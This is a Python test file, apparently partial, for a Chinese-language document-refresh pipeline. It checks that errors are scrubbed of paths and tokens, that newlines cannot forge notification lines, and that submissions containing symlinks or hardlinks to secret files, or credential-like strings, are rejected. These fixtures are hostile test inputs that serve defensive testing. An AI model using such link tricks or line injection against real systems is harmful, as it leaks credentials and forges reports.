    assert "someone" not in j["autoexec"].get("error", "") and "ghp_" not in j["autoexec"].get("error", "")
    assert "ghp_" not in json.dumps(j["history"], ensure_ascii=False)


def test_digest_refresh_title_folds_newlines(state):
    """agy F2-07 / R2：标题里的换行在 Telegram 汇报里会伪造一行（如「- 已更新：…」），要折成一行。"""
    import approvals_digest as D
    j = {"key": "k", "kind": "refresh", "title": "某文档\n- 已更新：伪造", "autoexec": {"error": "x"}, "review_id": "rv_1"}
    for to in ("executing", "done", "blocked"):
        assert "\n" not in D.line(j, {"to": to, "reason": "r"})


def test_link_fallback_is_browser_route():
    """agy F2-06：服务来源缺 web_url 时兜底链接要是浏览器页 /r/:id（/reviews/:id 在服务上没有页面路由）。"""
    j = {"source": A.SERVICE, "review_id": "rv_9"}
    assert R.link(j) == f"{A.SERVICE_BASE.rstrip('/')}/r/rv_9"


def test_refresh_fail_scrubs_reason(state):
    """agy F2-03④：启动前失败的异常文本可能带本机路径 / 令牌，通知与服务端 error 都要先擦。"""
    svc = FakeService([3])
    key = _stuck_refresh(svc)
    j = R.read_ledger()["jobs"][key]
    out = R.refresh_fail(j, LaunchDeps(svc, state), "启动前拉原文失败：[Errno 2] /Users/someone/x token=ghp_" + "a1" * 20)
    assert "someone" not in out and "ghp_" not in out
    last = svc.patches()[-1]
    assert "someone" not in last["error"] and "ghp_" not in last["error"]


def _at_writer(state, svc):
    key, c, deps = _research_exited(state, svc, "笔记\n" + DONE_ST)
    return key, c, deps, R.load_json(os.path.join(R.work_dir(key), "write.dispatch.json"))


def test_writer_ok_goes_submit_and_failure_reads_write_log(state):
    svc = SubmitService([3])
    key, c, deps, wdisp = _at_writer(state, svc)
    with open(os.path.join(R.work_dir(key), "write.log"), "w") as f:
        f.write("WRITE-LOG-TAIL\n")
    with open(os.path.join(R.work_dir(key), "worker.log"), "w") as f:
        f.write("RESEARCH-LOG-TAIL\n")
    _finish_run(wdisp, "写坏了", subtype="error_max_turns", rc=1)
    R.check_refresh_writer(R.read_ledger()["jobs"][key], c, deps)
    w = R.read_ledger()["jobs"][key]["autoexec"]["worker"]
    assert "WRITE-LOG-TAIL" in w and "RESEARCH-LOG-TAIL" not in w
    _finish_run(wdisp, "写好了\n" + DONE_ST)
    R.patch(key, phase="r_writing")
    R.check_refresh_writer(R.read_ledger()["jobs"][key], c, deps)
    assert R.read_ledger()["jobs"][key]["autoexec"]["phase"] == "r_submit"


def _write_out(c, key, files):
    out = os.path.join(R.out_dir({"key": key}, c), "out")
    for rel, text in files.items():
        os.makedirs(os.path.dirname(os.path.join(out, rel)), exist_ok=True)
        with open(os.path.join(out, rel), "w", encoding="utf-8") as f:
            f.write(text)
    return out


def test_submit_posts_docs_matching_source_list(state):
    svc = SubmitService([3])
    key, c, deps, _ = _at_writer(state, svc)
    R.patch(key, phase="r_submit", worker="改了价格")
    _write_out(c, key, {p: f"新版 {p}" for p in DOCS})
    R.do_refresh_submit(R.read_ledger()["jobs"][key], c, deps)
    (body,) = svc.posts()
    assert sorted(d["path"] for d in body["documents"]) == sorted(DOCS)
    assert body["refresh_request_id"] == REQ and body["base_revision_no"] == 3 and "改了价格" in body["change_note"]
    assert R.read_ledger()["jobs"][key]["autoexec"]["phase"] == "r_verify"


@pytest.mark.parametrize("case", ["missing", "extra", "symlink", "hardlink", "not_md", "secret"])
def test_submit_rejects_bad_out(state, case):
    """F8：out/ 文档清单必须与原文一致；符号链接 / 硬链接（可能指向 home 下凭据）/ 非 .md / 疑似凭据 → 不提交。"""
    svc = SubmitService([3])
    key, c, deps, _ = _at_writer(state, svc)
    R.patch(key, phase="r_submit", worker="x")
    files = {p: f"新版 {p}" for p in DOCS}
    if case == "missing":
        files.pop(DOCS[1])
    if case == "extra":
        files["docs/new.zh-CN.md"] = "塞进来的新文档"
    if case == "not_md":
        files["docs/x.sh"] = "echo"
    if case == "secret":
        files[DOCS[0]] = "token = ghp_" + "b2" * 20
    out = _write_out(c, key, files)
    victim = os.path.join(str(state), "victim-secret.txt")
    with open(victim, "w") as f:
        f.write("SECRET-CONTENT")
    if case == "symlink":
        os.remove(os.path.join(out, DOCS[1]))
        os.symlink(victim, os.path.join(out, DOCS[1]))
    if case == "hardlink":
        os.remove(os.path.join(out, DOCS[1]))
        os.link(victim, os.path.join(out, DOCS[1]))
    R.do_refresh_submit(R.read_ledger()["jobs"][key], c, deps)
    assert svc.posts() == []
    a = R.read_ledger()["jobs"][key]["autoexec"]
    assert a["phase"] == "r_verify" and "未提交" in a["worker"]


def test_submit_403_retries_then_gives_up_failed(state):
    """服务端 403：每轮计错重试，满 retry_limit 次 give_up → PATCH failed、台账 blocked、phase closed，不误报 done。"""
    import urllib.error
    svc = SubmitService([3], post_error=urllib.error.HTTPError("u", 403, "Forbidden", {}, None))
    key, c, deps, _ = _at_writer(state, svc)
    _selftest_ok()
    R.patch(key, phase="r_submit", worker="x")
    _write_out(c, key, {p: f"新版 {p}" for p in DOCS})
    outs = [R.run_once(c, deps) for _ in range(3)]
    assert "第 1/3 次" in outs[0] and "第 2/3 次" in outs[1] and outs[2].startswith("门下更新：卡住"), outs
    assert len(svc.posts()) == 3
    j = R.read_ledger()["jobs"][key]
    assert j["state"] == "blocked" and j["autoexec"]["phase"] == "closed"
    assert svc.patches()[-1]["status"] == "failed" and "403" in svc.patches()[-1]["error"]
    assert "done" not in [p.get("status") for p in svc.patches()]


def test_give_up_refresh_scrubs_and_links_retry(state):
    """agy F2-03④ / F2-05：give_up 的「更新」单路径——服务端 error、台账、通知行都先擦路径/令牌，通知行带重试入口。"""
    svc = SubmitService([3])
    key, c, deps, _ = _at_writer(state, svc)
    tok = "ghp_" + "a1" * 20
    out = R.give_up(R.read_ledger()["jobs"][key], c, deps, f"OSError: /Users/someone/x 打不开 token={tok}")
    assert out.startswith("门下更新：卡住") and "重试：在门下点「更新」" in out, out
    last = svc.patches()[-1]
    assert last["status"] == "failed"
    j = R.read_ledger()["jobs"][key]
    for s in (out, last["error"], j["autoexec"]["error"]):
        assert "someone" not in s and tok not in s, s


def test_notification_lines_fold_title_newlines(state):
    """Fable R3-F2-4 / agy R3-F2-3：give_up / refresh_fail / do_refresh_verify 的通知行标题也要折成一行，
    否则标题里的换行会在 Telegram 里伪造一行（如「- 已更新：…」）。"""
    fake = "会过时的折\n- 已更新：伪造行"
    svc = SubmitService([3])
    key, c, deps, _ = _at_writer(state, svc)
    with A.ledger() as data:
        data["jobs"][key]["title"] = fake
    out = R.give_up(R.read_ledger()["jobs"][key], c, deps, "x")
    assert "\n- 已更新" not in out and "会过时的折 - 已更新：伪造行" in out, out

    svc2 = FakeService([3])
    key2 = _stuck_refresh(svc2)
    j = dict(R.read_ledger()["jobs"][key2], title=fake)
    out2 = R.refresh_fail(j, LaunchDeps(svc2, state), "x")
    assert "\n- 已更新" not in out2 and "会过时的折 - 已更新：伪造行" in out2, out2

    # 其余通知行（give_up 非更新单、do_refresh_verify 成功 / 失败）：源码里不再有裸拼标题的通知 return
    import inspect
    for fn in (R.give_up, R.refresh_fail, R.do_refresh_verify):
        src = inspect.getsource(fn)
        bare = [ln for ln in src.splitlines() if "return f\"门下" in ln and "{job.get('title')}" in ln]
        assert not bare, (fn.__name__, bare)


def test_hd_rc3_on_refresh_is_explicit(state):
    class Rc3(CtxDeps):
        def hd(self, args):
            return (3, "", '{"error": "exists"}') if args[0] == "create" else (0, "{}", "")
    svc = SubmitService([3])
    ingest(svc)
    key = A.refresh_key(RID, REQ)
    R.claim_refresh(key)
    with pytest.raises(R.StepError, match="已存在"):
        R.do_refresh_dispatch(R.read_ledger()["jobs"][key], dict(cfg(outputs_dir=str(state / "out")), _selftest_ok=True),
                              Rc3(svc, state))
